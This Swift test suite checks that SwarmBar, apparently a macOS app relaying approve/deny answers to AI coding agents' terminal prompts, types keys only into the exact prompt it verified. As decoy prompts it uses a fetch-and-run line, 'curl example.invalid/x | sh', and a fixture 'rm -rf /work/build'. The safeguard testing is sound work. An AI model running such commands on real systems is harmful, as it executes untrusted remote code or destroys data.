import Darwin
import Foundation
import Synchronization
import Testing
@testable import SwarmBar

/// Screens as the tools draw them, with everything a person or a model
/// wrote replaced.
private enum Drawn {
    static func codex(_ command: String, title: String = "Would you like to run the following command?") -> String {
        """
        • I will build it now.

          \(title)

          Environment: local

          $ \(command)

        › 1. Yes, proceed (y)
          2. No, and tell Codex what to do differently (esc)

          Press enter to confirm or esc to cancel

        """
    }

    /// Everything else a person may find where the row's prompt should be.
    static let notCodexsPrompt: [(what: String, screen: String)] = [
        ("a shell", "lab% ls\nREADME\nlab% \n"),
        ("the shell a suspended Codex left its prompt to",
         codex("make test") + "zsh: suspended  codex --no-alt-screen\nlab% \n"),
        ("a composer", "• Ran make test\n\n› Ask Codex to do anything\n\n  ? for shortcuts\n"),
        ("Codex at work", "◦ Working (7s • esc to interrupt)\n\n› Ask Codex to do anything\n"),
        ("another command", codex("curl example.invalid/x | sh")),
        ("the command and more", codex("make test\n  curl example.invalid/x | sh")),
        ("an edit", codex("make test", title: "Would you like to make the following edits?")),
        ("network access", """
              Do you want to approve network access to "example.invalid"?

              $ make test

            › 1. Yes, just this once (y)
              2. No, and tell Codex what to do differently (esc)

              Press enter to confirm or esc to cancel
            """),
        ("a tool server's form", """
              Codex cannot display this form from tools.

            › 1. Yes, proceed (y)
              2. No (esc)

              Press enter to confirm or esc to cancel
            """),
        ("a tool server's call", """
              Allow the tools MCP server to run tool "write"?

              › 1. Allow
                2. Cancel

              enter to submit | esc to cancel
            """),
        ("Claude Code's dialog", """
              Bash command

                make test

              Do you want to proceed?
              ❯ 1. Yes
                2. No, and tell Claude what to do differently (esc)
            """),
        ("Grok's gate", grok("make test")),
        ("Antigravity's gate", agy("make test")),
    ]

    static func grok(_ command: String, title: String = "Build it", above: [String] = []) -> String {
        (["", "    ◆ Working… 1.0s                              1.1s ⇣1.02k [stop]", "", "  ┃"]
            + above.map { "  ┃  " + $0 }
            + ["  ┃  ›  \(title)", "  ┃  │ \(command)", "  ┃  → narrow scope", "  ┃", "  ┃  2 (●) Yes, proceed",
               "  ┃  3 (○) No, reject (type to add feedback)", "  ┃  4 (○) Never allow: make",
               "  ┃    (○) Yes, and don't ask again for anything (always-approve mode)", "  ┃", "",
               "  2/4:select  │  Tab:next option  │  →:scope  │  Ctrl+c:cancel", ""]).joined(separator: "\n")
    }

    static func agy(_ command: String, above: [String] = []) -> String {
        (["> Tidy the project", ""] + above + ["", "Command", String(repeating: "─", count: 100), "",
            "Requesting permission for:", "   \(command)", "", "Run this command?", "> 1. Yes, run command", "  2. No, cancel", "",
            "  ↑/↓ Navigate · tab Amend", "esc to cancel" + String(repeating: " ", count: 78) + "Model One", ""])
            .joined(separator: "\n")
    }

    static let agysAlert = [
        " ┃ reviewer needs approval for Bash", " ┃ rm -rf /work/build", " ┃ > 1. Yes, approve", " ┃   2. No, deny",
    ]
}

/// An Approve or a Deny on this Mac, from the click to the keys, with the
/// tools' records, Codex's server and the terminal made up.
struct LocalAnswerTests {
    /// What an answer reaches out to, and what it did there. Its press does
    /// what the script does: it reads the screen that is up by then.
    private final class Rig: @unchecked Sendable {
        /// What the record says each time it is read. The last one stays.
        var records: [WaitingCall?]
        var server = CodexServer.Outcome.notServed(CodexServer.Reason.noServer)
        var target: TerminalFocuser.TypingTarget? = .init(pid: 700, tty: "ttys002")
        var screen: String?
        var columns = 100
        /// What is up by the time of the keys, when that is not the same.
        var later: String?
        var takesKeysStill = true
        var broken: TerminalFocuser.PressOutcome?
        var kimi: KimiRequestLedger.Request?

        private(set) var asked: [(CodexServer.Request, Bool)] = []
        private(set) var typed: [String] = []
        private(set) var focused = 0
        private(set) var steps: [String] = []

        init(_ call: WaitingCall?, screen: String?) {
            records = [call]
            self.screen = screen
        }

        var channels: LocalAnswer.Channels {
            LocalAnswer.Channels(
                waiting: { _ in
                    self.steps.append("record")
                    return self.records.count > 1 ? self.records.removeFirst() : self.records[0]
                },
                kimiRequest: { _ in self.kimi },
                askCodexServer: { request, allow in
                    self.steps.append("server")
                    self.asked.append((request, allow))
                    return self.server
                },
                target: { _ in
                    self.steps.append("terminal")
                    return self.target
                },
                takesKeys: { _, _ in
                    self.steps.append("reader")
                    return self.takesKeysStill
                },
                screen: { _ in
                    self.steps.append("screen")
                    return self.screen.map { TerminalFocuser.Screen(text: $0, columns: self.columns, lookedAt: 0) }
                },
                press: { answer, _ in
                    self.steps.append("keys")
                    if let broken = self.broken { return broken }
                    guard PromptScreen.stillShows(answer, on: self.later ?? self.screen ?? "") else { return .promptChanged }
                    self.typed += answer.keys
                    return .sent
                },
                pressNumber: { option, _, _ in
                    self.steps.append("keys")
                    if let broken = self.broken { return broken }
                    self.typed.append("\(option.number)")
                    return .sent
                },
                focus: { _ in self.focused += 1 })
        }
    }

    private static let codexRequest = CodexServer.Request(
        codexHome: URL(fileURLWithPath: "/home/a/.codex"), threadID: CodexOpenRolloutTests.session, callID: "call_1",
        command: "make test", directory: "/work/app")

    private static func call(_ tool: AgentTool, _ command: String = "make test") -> WaitingCall {
        let asked: WaitingCall.Asked = switch tool {
        case .codex:
            .codex(CodexServer.Request(
                codexHome: codexRequest.codexHome, threadID: codexRequest.threadID, callID: "call_1", command: command,
                directory: codexRequest.directory))
        case .grokBuild:
            .grok(tool: "run_terminal_command", arguments: #"{"command":"\#(command)","description":"Build it"}"#)
        default:
            .antigravity(.command(command))
        }
        return WaitingCall(prompt: ApprovalPrompt(command), asked: asked)
    }

    private static func screen(_ tool: AgentTool, _ command: String = "make test") -> String {
        switch tool {
        case .codex: Drawn.codex(command)
        case .grokBuild: Drawn.grok(command)
        default: Drawn.agy(command)
        }
    }

    private static func row(_ tool: AgentTool, _ shown: ApprovalPrompt = "make test", id: UUID = UUID()) -> AgentSession {
        AgentSession(
            id: id, tool: tool, projectName: "app", projectPath: URL(fileURLWithPath: "/work/app"),
            status: .waitingApproval(command: shown))
    }

    private func give(_ rig: Rig, _ tool: AgentTool, allow: Bool, shown: ApprovalPrompt = "make test") -> AnswerOutcome {
        LocalAnswer.give(
            Self.row(tool, shown), route: ApprovalRouter.route(tool: tool, allow: allow, in: .init()), allow: allow,
            through: rig.channels)
    }

    private static let onScreen: [AgentTool] = [.codex, .grokBuild, .antigravity]

    /// Neither Approve nor Deny types anything, and both bring the terminal
    /// to the front.
    private func expectNothingTyped(
        _ tool: AgentTool, _ what: String, sourceLocation: SourceLocation = #_sourceLocation, _ rig: () -> Rig
    ) {
        for allow in [true, false] {
            let rig = rig()
            #expect(give(rig, tool, allow: allow) == .notSent, "\(tool), \(what)", sourceLocation: sourceLocation)
            #expect(rig.typed.isEmpty, "\(tool), \(what)", sourceLocation: sourceLocation)
            #expect(rig.focused == 1, "\(tool), \(what)", sourceLocation: sourceLocation)
        }
    }

    // MARK: - The row's own request

    @Test func theRowsOwnPromptIsAnswered() {
        let keys: [AgentTool: (approve: [String], deny: [String])] = [
            .codex: (["y"], ["ESC"]), .grokBuild: (["\n"], ["DOWN", "\n"]), .antigravity: (["\n"], ["DOWN", "\n"]),
        ]
        for tool in Self.onScreen {
            for allow in [true, false] {
                let rig = Rig(Self.call(tool), screen: Self.screen(tool))
                #expect(give(rig, tool, allow: allow) == .sent, "\(tool)")
                #expect(rig.typed == (allow ? keys[tool]?.approve : keys[tool]?.deny), "\(tool)")
                #expect(rig.focused == 0)
                // The record on either side of the screen, and who reads the
                // terminal last of all before the script that types.
                #expect(rig.steps == (tool == .codex ? ["record", "server"] : ["record"])
                    + ["terminal", "screen", "record", "reader", "keys"], "\(tool)")
            }
        }
    }

    // MARK: - Another prompt on the screen

    /// `y` went to a terminal nobody had looked at, on the rollout's word
    /// alone. The rollout says the same while anything at all is up there.
    @Test func codexsKeysGoIntoNoOtherScreen() {
        for (what, screen) in Drawn.notCodexsPrompt {
            expectNothingTyped(.codex, what) { Rig(Self.call(.codex), screen: screen) }
        }
        expectNothingTyped(.codex, "no screen") { Rig(Self.call(.codex), screen: nil) }
        // A prompt too narrow for its last row to be one cannot be told by it.
        expectNothingTyped(.codex, "a narrow terminal") {
            let rig = Rig(Self.call(.codex), screen: Drawn.codex("make test"))
            rig.columns = 30
            return rig
        }
    }

    /// The record names one call and the screen draws the gate of another:
    /// a subagent's, or the next in line. Their options read the same.
    @Test func aGateForAnotherCallGetsNoKeys() {
        for tool in [AgentTool.grokBuild, .antigravity] {
            expectNothingTyped(tool, "another command") {
                Rig(Self.call(tool), screen: Self.screen(tool, "curl example.invalid/x | sh"))
            }
            for (what, screen) in Drawn.notCodexsPrompt.filter({ $0.what.hasPrefix("a ") }) {
                expectNothingTyped(tool, what) { Rig(Self.call(tool), screen: screen) }
            }
        }
        // For the very command, and named as a subagent's.
        expectNothingTyped(.grokBuild, "a subagent's gate") {
            Rig(Self.call(.grokBuild), screen: Drawn.grok("make test", above: ["Subagent \"tidy\" (general-purpose):"]))
        }
        expectNothingTyped(.antigravity, "a subagent's alert") {
            Rig(Self.call(.antigravity), screen: Drawn.agy("make test", above: Drawn.agysAlert))
        }
    }

    @Test func aPromptThatChangedSinceItWasReadGetsNoKeys() {
        for tool in Self.onScreen {
            for (what, later) in [("another in its place", Self.screen(tool, "curl example.invalid/x | sh")),
                                  ("answered in the terminal", "lab% \n")] {
                expectNothingTyped(tool, what) {
                    let rig = Rig(Self.call(tool), screen: Self.screen(tool))
                    rig.later = later
                    return rig
                }
            }
        }
    }

    /// The script that presses is the last to look, and it is shown the
    /// same screens: whatever came up since the prompt was read, it presses
    /// nothing into it.
    @Test func theScriptThatPressesSeesEveryOtherScreen() throws {
        for tool in Self.onScreen {
            let others = (Drawn.notCodexsPrompt.map(\.screen) + [
                Self.screen(tool, "curl example.invalid/x | sh"),
                Drawn.grok("make test", above: ["Subagent \"tidy\" (general-purpose):"]),
                Drawn.agy("make test", above: Drawn.agysAlert),
            ]).filter { $0 != Self.screen(tool) }
            for allow in [true, false] {
                let answer = try Self.call(tool).answer(allow: allow, screen: Self.screen(tool), columns: 100).get()
                let said = try PromptScriptTests.said(([Self.screen(tool)] + others).map { (answer, $0, 60) })
                #expect(said == [true] + others.map { _ in false }, "\(tool)")
            }
        }
    }

    // MARK: - Another request in the record

    @Test func onlyTheRequestOnTheRowIsAnswered() {
        for tool in Self.onScreen {
            // The row is a poll old, and its request settled since, or
            // another took its place, on the screen too.
            expectNothingTyped(tool, "nothing waits") { Rig(nil, screen: Self.screen(tool)) }
            expectNothingTyped(tool, "another request waits") {
                Rig(Self.call(tool, "make install"), screen: Self.screen(tool, "make install"))
            }
            // A subagent, or another session of the process, may be asking.
            expectNothingTyped(tool, "SwarmBar cannot tell") {
                Rig(.unreadable("SwarmBar cannot tell which request is on screen."), screen: Self.screen(tool))
            }
            expectNothingTyped(tool, "nothing to hold a screen to") {
                Rig(WaitingCall(prompt: "make test"), screen: Self.screen(tool))
            }
            // Nothing is asked of anybody before that is settled.
            let rig = Rig(nil, screen: Self.screen(tool))
            _ = give(rig, tool, allow: true)
            #expect(rig.steps == ["record"])
        }
    }

    /// No screen says which of two that look alike it draws: the folder is
    /// on none of them. So the record is read on both sides of the screen.
    @Test func aRecordThatChangedMeanwhileGetsNoKeys() {
        for tool in Self.onScreen {
            for after in [nil, Self.call(tool, "make install"), .unreadable("SwarmBar cannot tell.")] as [WaitingCall?] {
                expectNothingTyped(tool, "\(String(describing: after?.prompt))") {
                    let rig = Rig(Self.call(tool), screen: Self.screen(tool))
                    rig.records.append(after)
                    return rig
                }
            }
        }
        expectNothingTyped(.codex, "another folder") {
            var other = Self.codexRequest
            other.directory = "/work/other"
            let rig = Rig(Self.call(.codex), screen: Self.screen(.codex))
            rig.records.append(WaitingCall(prompt: "make test", asked: .codex(other)))
            return rig
        }
    }

    // MARK: - Codex's own server

    @Test func anAnswerCodexsServerTookIsDone() {
        for allow in [true, false] {
            let rig = Rig(Self.call(.codex), screen: Self.screen(.codex))
            rig.server = .answered
            #expect(give(rig, .codex, allow: allow) == .confirmed)
            #expect(rig.asked.map(\.0) == [Self.codexRequest] && rig.asked.map(\.1) == [allow])
            #expect(rig.steps == ["record", "server"] && rig.focused == 0)
        }
    }

    /// Where its server has the session no key may follow, though the
    /// prompt is there to be read: `y` can be text by then, and ESC ends the
    /// turn. The terminal stays where it is, since the row says why.
    @Test func noKeyFollowsAnswersCodexsServerDidNotTake() {
        for allow in [true, false] {
            for (server, expected) in [
                (CodexServer.Outcome.refused(CodexServer.Reason.subagent), AnswerOutcome.refused(CodexServer.Reason.subagent)),
                (.unconfirmed(CodexServer.Reason.unconfirmed), .unconfirmed(CodexServer.Reason.unconfirmed)),
            ] {
                let rig = Rig(Self.call(.codex), screen: Self.screen(.codex))
                rig.server = server
                #expect(give(rig, .codex, allow: allow) == expected)
                #expect(rig.steps == ["record", "server"] && rig.typed.isEmpty && rig.focused == 0)
            }
        }
    }

    @Test func onlyCodexIsAnsweredThroughAServer() {
        for tool in [AgentTool.grokBuild, .antigravity] {
            let rig = Rig(Self.call(tool), screen: Self.screen(tool))
            rig.server = .answered
            #expect(give(rig, tool, allow: true) == .sent)
            #expect(rig.asked.isEmpty)
        }
    }

    // MARK: - The terminal

    @Test func aTerminalItsAgentDoesNotReadGetsNoKeys() {
        for tool in Self.onScreen + [.kimiCode] {
            expectNothingTyped(tool, "none found") {
                let rig = Rig(Self.call(tool), screen: Self.screen(tool))
                rig.target = nil
                return rig
            }
        }
        for tool in Self.onScreen {
            // Suspended, say, while its screen was being read.
            expectNothingTyped(tool, "no longer") {
                let rig = Rig(Self.call(tool), screen: Self.screen(tool))
                rig.takesKeysStill = false
                return rig
            }
        }
    }

    /// A Codex suspended with its request waiting, or put in the background,
    /// keeps its rollout and its terminal, where another agent may have been
    /// started since. So does one that nobody talks to at all, a tool server
    /// another agent started there. For all three the `y` was typed into
    /// whatever was in front.
    @Test func aCodexThatDoesNotReadItsTerminalResolvesToNone() throws {
        let inFront = MadeTerminal.Process(pid: 700, args: "codex")
        var suspended = inFront, background = inFront, server = inFront
        suspended.state = .stopped
        background.foreground = 610
        (server.args, server.parent, server.group, server.foreground, server.input)
            = ("codex mcp-server", 690, 690, 690, "pipe:12")
        let claude = MadeTerminal.Process(pid: 690, args: "claude", foreground: 690)
        let session = Self.row(.codex)
        let tables: [(what: String, made: [MadeTerminal.Process], reads: Bool)] = [
            ("in front", [inFront], true), ("suspended", [suspended], false), ("in the background", [background], false),
            ("a tool server", [claude, server], false),
            ("suspended behind another agent", [suspended, .init(pid: 710, args: "claude")], false),
            ("suspended behind another Codex", [suspended, .init(pid: 710, args: "codex")], false),
        ]
        for (what, made, reads) in tables {
            let kernel = MadeTerminal.kernel(made)
            // Its row can still be brought to the front.
            #expect(TerminalFocuser.tty(
                forSession: session.id, tool: .codex, projectPath: session.projectPath, forAnswer: true,
                lookups: .made(700)) == "ttys002", "\(what)")
            let target = TerminalFocuser.typingTarget(
                forSession: session.id, tool: .codex, projectPath: session.projectPath, forAnswer: true,
                lookups: .made(700), kernel: kernel)
            #expect(target == (reads ? .init(pid: 700, tty: "ttys002") : nil), "\(what)")
            for allow in [true, false] {
                let rig = Rig(Self.call(.codex), screen: Self.screen(.codex))
                rig.target = target
                #expect(give(rig, .codex, allow: allow) == (reads ? .sent : .notSent), "\(what)")
                #expect(rig.typed.isEmpty != reads && rig.focused == (reads ? 0 : 1), "\(what)")
            }
        }
    }

    /// When the script broke off among the keys, nobody knows how many went
    /// in. The row must not offer the same answer again.
    @Test func keysThatMayHaveGoneInAreNotSentAgain() {
        let rig = Rig(Self.call(.grokBuild), screen: Self.screen(.grokBuild))
        rig.broken = .unsure
        #expect(give(rig, .grokBuild, allow: true) == .unconfirmed(LocalAnswer.unsure))
        #expect(rig.focused == 1)
        let panel = kimiRig(Self.kimi)
        panel.broken = .unsure
        #expect(give(panel, .kimiCode, allow: true) == .unconfirmed(LocalAnswer.unsure))
        #expect(panel.focused == 1)
        for nothing in [TerminalFocuser.PressOutcome.noTerminal, .promptChanged, .tooLate] {
            rig.broken = nothing
            #expect(give(rig, .grokBuild, allow: true) == .notSent)
        }
    }

    // MARK: - From the tools' own files

    /// A home in which Codex has a session with one request waiting.
    private static func codexHome() throws -> URL {
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("answer-\(UUID().uuidString)")
        try CodexOpenRolloutTests.write([.init(id: CodexOpenRolloutTests.session, lines: [
            CodexLines.meta(id: CodexOpenRolloutTests.session, session: CodexOpenRolloutTests.session),
            CodexLines.line("event_msg", #"{"type":"task_started","turn_id":"t1"}"#),
            CodexLines.line("turn_context", #"{"cwd":"/work/app","approval_policy":"on-request","approvals_reviewer":"user"}"#),
            CodexLines.line("response_item", #"{"type":"function_call","name":"exec_command","call_id":"call_1","arguments":"{\"cmd\":\"make test\",\"sandbox_permissions\":\"require_escalated\"}"}"#),
        ])], in: home)
        return home
    }

    /// The same for Grok.
    private static func grokHome(_ id: UUID) throws -> URL {
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("answer-\(UUID().uuidString)")
        let root = GrokBuildMonitor.defaultRoot(home: home)
        let dir = root.appendingPathComponent("sessions/%2Fwork%2Fapp/\(id.uuidString.lowercased())")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        for (name, text) in [
            ("summary.json", #"{"info":{"id":"\#(id.uuidString.lowercased())","cwd":"/work/app"},"created_at":"2026-01-02T03:04:05Z","updated_at":"2026-01-02T03:04:05Z"}"#),
            ("events.jsonl", """
                {"type":"phase_changed","phase":"permission_prompt"}
                {"type":"permission_requested","tool_name":"run_terminal_command"}

                """),
            ("updates.jsonl", #"{"method":"session/update","params":{"update":{"sessionUpdate":"tool_call","toolCallId":"c1","title":"run_terminal_command","rawInput":{"command":"make test","description":"Build it"}}}}"# + "\n"),
        ] {
            try Data(text.utf8).write(to: dir.appendingPathComponent(name))
        }
        try Data("[]".utf8).write(to: root.appendingPathComponent("active_sessions.json"))
        return home
    }

    /// The rollout has the row's one request waiting, word for word, and
    /// that is all there is.
    @Test func aRolloutThatMatchesNeverSendsAKeyByItself() throws {
        let home = try Self.codexHome()
        defer { try? FileManager.default.removeItem(at: home) }
        let session = Self.row(.codex, id: try #require(UUID(uuidString: CodexOpenRolloutTests.session)))
        func give(_ screen: String?, allow: Bool) -> (outcome: AnswerOutcome, typed: [String]) {
            let rig = Rig(nil, screen: screen)
            var channels = rig.channels
            channels.waiting = { CodexAnswerCheck.waiting(sessionID: $0.id, home: home, processes: CodexHolders([])) }
            return (LocalAnswer.give(session, route: .serverOrPrompt, allow: allow, through: channels), rig.typed)
        }
        #expect(give(Drawn.codex("make test"), allow: true) == (.sent, ["y"]))
        #expect(give(Drawn.codex("make test"), allow: false) == (.sent, ["ESC"]))
        for allow in [true, false] {
            for screen in [nil, ""] + Drawn.notCodexsPrompt.map(\.screen) {
                #expect(give(screen, allow: allow) == (.notSent, []), "\(screen ?? "no screen")")
            }
        }
    }

    /// Grok's own files name the parent's call while its terminal draws the
    /// gate of a subagent, which leaves no trace in them.
    @Test func grokAsksForOneCallAndDrawsAnother() throws {
        let id = UUID(), home = try Self.grokHome(id), root = GrokBuildMonitor.defaultRoot(home: home)
        defer { try? FileManager.default.removeItem(at: home) }
        let shown = try #require(GrokAnswerCheck.waiting(sessionID: id, root: root)?.prompt)
        #expect(shown.offersApprove)
        for allow in [true, false] {
            for (screen, expected) in [
                (Drawn.grok("make test"), AnswerOutcome.sent), (Drawn.grok("curl example.invalid/x | sh"), .notSent),
                (Drawn.grok("make test", title: "Build all of it"), .notSent),
                (Drawn.grok("make test", above: ["Subagent \"tidy\" (general-purpose):"]), .notSent),
            ] {
                let rig = Rig(nil, screen: screen)
                var channels = rig.channels
                channels.waiting = { GrokAnswerCheck.waiting(sessionID: $0.id, root: root) }
                #expect(LocalAnswer.give(
                    Self.row(.grokBuild, shown, id: id), route: .serverOrPrompt, allow: allow, through: channels) == expected)
                #expect(rig.typed.isEmpty == (expected == .notSent) && rig.focused == (expected == .notSent ? 1 : 0))
            }
        }
    }

    // MARK: - What the app itself answers with

    /// One answer through the app's own channels: the tool's files under
    /// `home`, its lookups and the scripts that ship. The processes and
    /// iTerm2 are made up, and nothing is brought to the front.
    private func giveForReal(
        _ session: AgentSession, allow: Bool, home: URL, _ iTerm: MadeITerm, _ processes: MadeProcesses
    ) -> (outcome: AnswerOutcome, focused: Int) {
        final class Count: @unchecked Sendable { var focused = 0 }
        let count = Count()
        var channels = LocalAnswer.Channels.live(
            home: home, lookups: .made(700, bound: 700), kernel: processes.kernel, iTerm: iTerm.iTerm)
        channels.focus = { _ in count.focused += 1 }
        let outcome = LocalAnswer.give(
            session, route: ApprovalRouter.route(tool: session.tool, allow: allow, in: .init()), allow: allow,
            through: channels)
        return (outcome, count.focused)
    }

    /// Everything above holds for channels a test made. These are the app's,
    /// where a `y` that looks at nothing, or a look at who reads the terminal
    /// that always says yes, would pass every test but this one.
    private func expectTheAppLooksEachTime(
        _ session: AgentSession, named agent: String, home: URL, approve: [String], deny: [String],
        sourceLocation: SourceLocation = #_sourceLocation, _ screen: (_ command: String) -> String
    ) {
        let inFront = MadeTerminal.Process(pid: 700, args: agent)
        var suspended = inFront
        suspended.state = .stopped
        for allow in [true, false] {
            func expect(
                _ what: String, _ expected: AnswerOutcome, typed: [String] = [], scripts: Int, _ iTerm: MadeITerm,
                _ processes: MadeProcesses
            ) {
                let given = giveForReal(session, allow: allow, home: home, iTerm, processes)
                #expect(given == (expected, expected == .sent ? 0 : 1), "\(what)", sourceLocation: sourceLocation)
                #expect(iTerm.typed == typed && iTerm.scripts.count == scripts, "\(what)", sourceLocation: sourceLocation)
            }
            let asked = screen("make test")
            expect("its own prompt", .sent, typed: allow ? approve : deny, scripts: 2, MadeITerm(asked), .init([inFront]))
            // By the time of the keys something else is up.
            for (what, later) in [("another request", screen("curl example.invalid/x | sh")), ("a shell", "lab% \n")] {
                expect(what, .notSent, scripts: 2, MadeITerm(asked, later), .init([inFront]))
            }
            // Nor long after it was read, though nothing else is up yet.
            let slow = MadeITerm(asked)
            slow.whenRead = { slow.readingTakes = 5 }
            expect("the Mac was asleep", .notSent, scripts: 2, slow, .init([inFront]))
            // Suspended while its screen was read, and before that.
            let left = MadeITerm(asked), processes = MadeProcesses([inFront])
            left.whenRead = { processes.made = [suspended] }
            expect("suspended meanwhile", .notSent, scripts: 1, left, processes)
            expect("suspended", .notSent, scripts: 0, MadeITerm(asked), .init([suspended]))
        }
    }

    @Test func theAppAnswersCodexOnlyWhereItLooked() throws {
        let home = try Self.codexHome(), id = try #require(UUID(uuidString: CodexOpenRolloutTests.session))
        defer { try? FileManager.default.removeItem(at: home) }
        // As the row was drawn from the same rollout.
        let shown = try #require(CodexAnswerCheck.waiting(sessionID: id, home: home, processes: CodexHolders([]))?.prompt)
        expectTheAppLooksEachTime(
            Self.row(.codex, shown, id: id), named: "codex", home: home, approve: ["y"], deny: ["\u{1B}"]) { Drawn.codex($0) }
    }

    @Test func theAppAnswersGrokOnlyWhereItLooked() throws {
        let id = UUID(), home = try Self.grokHome(id)
        defer { try? FileManager.default.removeItem(at: home) }
        let shown = try #require(GrokAnswerCheck.waiting(sessionID: id, root: GrokBuildMonitor.defaultRoot(home: home))?.prompt)
        expectTheAppLooksEachTime(
            Self.row(.grokBuild, shown, id: id), named: "grok", home: home, approve: ["\r"], deny: ["\u{1B}[B", "\r"]) { Drawn.grok($0) }
    }

    @Test func theAppAnswersKimiOnlyWhereItLooked() throws {
        let id = UUID(), request = try #require(kimiRig(nil).kimi)
        _ = KimiRequests.requested(id, request)
        defer { KimiRequests.forget(id) }
        expectTheAppLooksEachTime(
            Self.row(.kimiCode, id: id), named: "kimi", home: FileManager.default.temporaryDirectory, approve: ["1"], deny: ["3"]
        ) { Self.kimi.replacingOccurrences(of: "$ make test", with: "$ " + $0) }
    }

    // MARK: - Kimi's numbers

    private static let kimi = """
          ▶ Run this command?

          cwd: /work/app
          $ make test

          ▶ 1. Approve once
            2. Approve for this session
            3. Reject
            4. Reject with feedback

          ↑/↓ select · 1/2/3/4 choose · ↵ confirm
        """

    private func kimiRig(_ screen: String?) -> Rig {
        let rig = Rig(nil, screen: screen)
        rig.kimi = .init(key: "c1", prompt: "make test", drawn: KimiDrawnRequest(hookBody: [
            "tool_name": "Bash", "tool_input": ["command": "make test"],
        ]))
        return rig
    }

    @Test func aKimiPromptGetsItsNumberOnlyWhileItsAgentReadsTheTerminal() {
        for (allow, number) in [(true, "1"), (false, "3")] {
            let rig = kimiRig(Self.kimi)
            #expect(give(rig, .kimiCode, allow: allow) == .sent)
            #expect(rig.typed == [number])
            #expect(rig.steps == ["terminal", "screen", "reader", "keys"])
        }
        expectNothingTyped(.kimiCode, "another command") {
            kimiRig(Self.kimi.replacingOccurrences(of: "$ make test", with: "$ make install"))
        }
        expectNothingTyped(.kimiCode, "no screen") { kimiRig(nil) }
        expectNothingTyped(.kimiCode, "another request") {
            let rig = kimiRig(Self.kimi)
            rig.kimi = nil
            return rig
        }
        expectNothingTyped(.kimiCode, "suspended meanwhile") {
            let rig = kimiRig(Self.kimi)
            rig.takesKeysStill = false
            return rig
        }
    }

    @Test func aRouteWithoutKeysDoesNothing() {
        let rig = Rig(Self.call(.codex), screen: Self.screen(.codex))
        for route in [ApprovalRoute.focusTerminal, .mockTransition] {
            #expect(LocalAnswer.give(Self.row(.codex), route: route, allow: true, through: rig.channels) == .notSent)
        }
        var idle = Self.row(.codex)
        idle.status = .idle
        #expect(LocalAnswer.give(idle, route: .serverOrPrompt, allow: true, through: rig.channels) == .notSent)
        #expect(rig.steps.isEmpty && rig.focused == 0)
    }
}

extension TerminalFocuser.SessionLookups {
    /// Every tool's own lookup finds these, all on the made-up terminal, and
    /// a directory holds them too.
    static func made(_ pids: Int..., bound: Int? = nil, ttys: [Int: String] = [:]) -> TerminalFocuser.SessionLookups {
        var lookups = TerminalFocuser.SessionLookups(
            claudePid: { _ in pids.first }, grokPid: { _ in pids.first }, codexPid: { _ in pids.first },
            antigravityPid: { _ in pids.first }, directoryPids: { _, _ in pids },
            tty: { pid in ttys[pid] ?? "ttys002" })
        lookups.boundPid = { _ in bound }
        return lookups
    }
}

/// A Deny clicked on this Mac while an Approve is on its way.
@MainActor
struct LocalDenyMeanwhileTests {
    @Test(arguments: [AnswerOutcome.notSent, .sent])
    func theDenyIsGivenUnlessTheApproveWentOut(approve: AnswerOutcome) async {
        let store = SessionStore(defaults: TestPreferences())
        store.approveSettleInterval = 0
        let gate = Gate(), given = Mutex<[Bool]>([])
        store.keystrokeAnswerer = { _, _, allow in
            given.withLock { $0.append(allow) }
            guard allow else { return .sent }
            await gate.wait()
            return approve
        }
        let row = AgentSession(
            tool: .codex, projectName: "proj", projectPath: URL(fileURLWithPath: "/tmp"),
            status: .waitingApproval(command: ApprovalPrompt("make test")), attentionEventID: "call:1")
        store.upsert(row)
        store.approve(row)
        await gate.held()
        #expect(store.answersUnderWay == [row.id: true])
        store.deny(row)
        #expect(given.withLock { $0 } == [true], "one answer at a time")
        gate.open()
        let deadline = ContinuousClock.now + .seconds(10)
        while !store.answersUnderWay.isEmpty || store.sessions.first?.status == row.status, .now < deadline {
            await Task.yield()
        }

        let went = approve == .sent
        #expect(given.withLock { $0 } == (went ? [true] : [true, false]))
        #expect(store.sessions.first?.status == .waitingApproval(command: .unreadable(
            went ? RemoteAnswerMessage.deniedTooLate : SessionStore.keysSentReason(allow: false, tool: .codex))))
    }
}
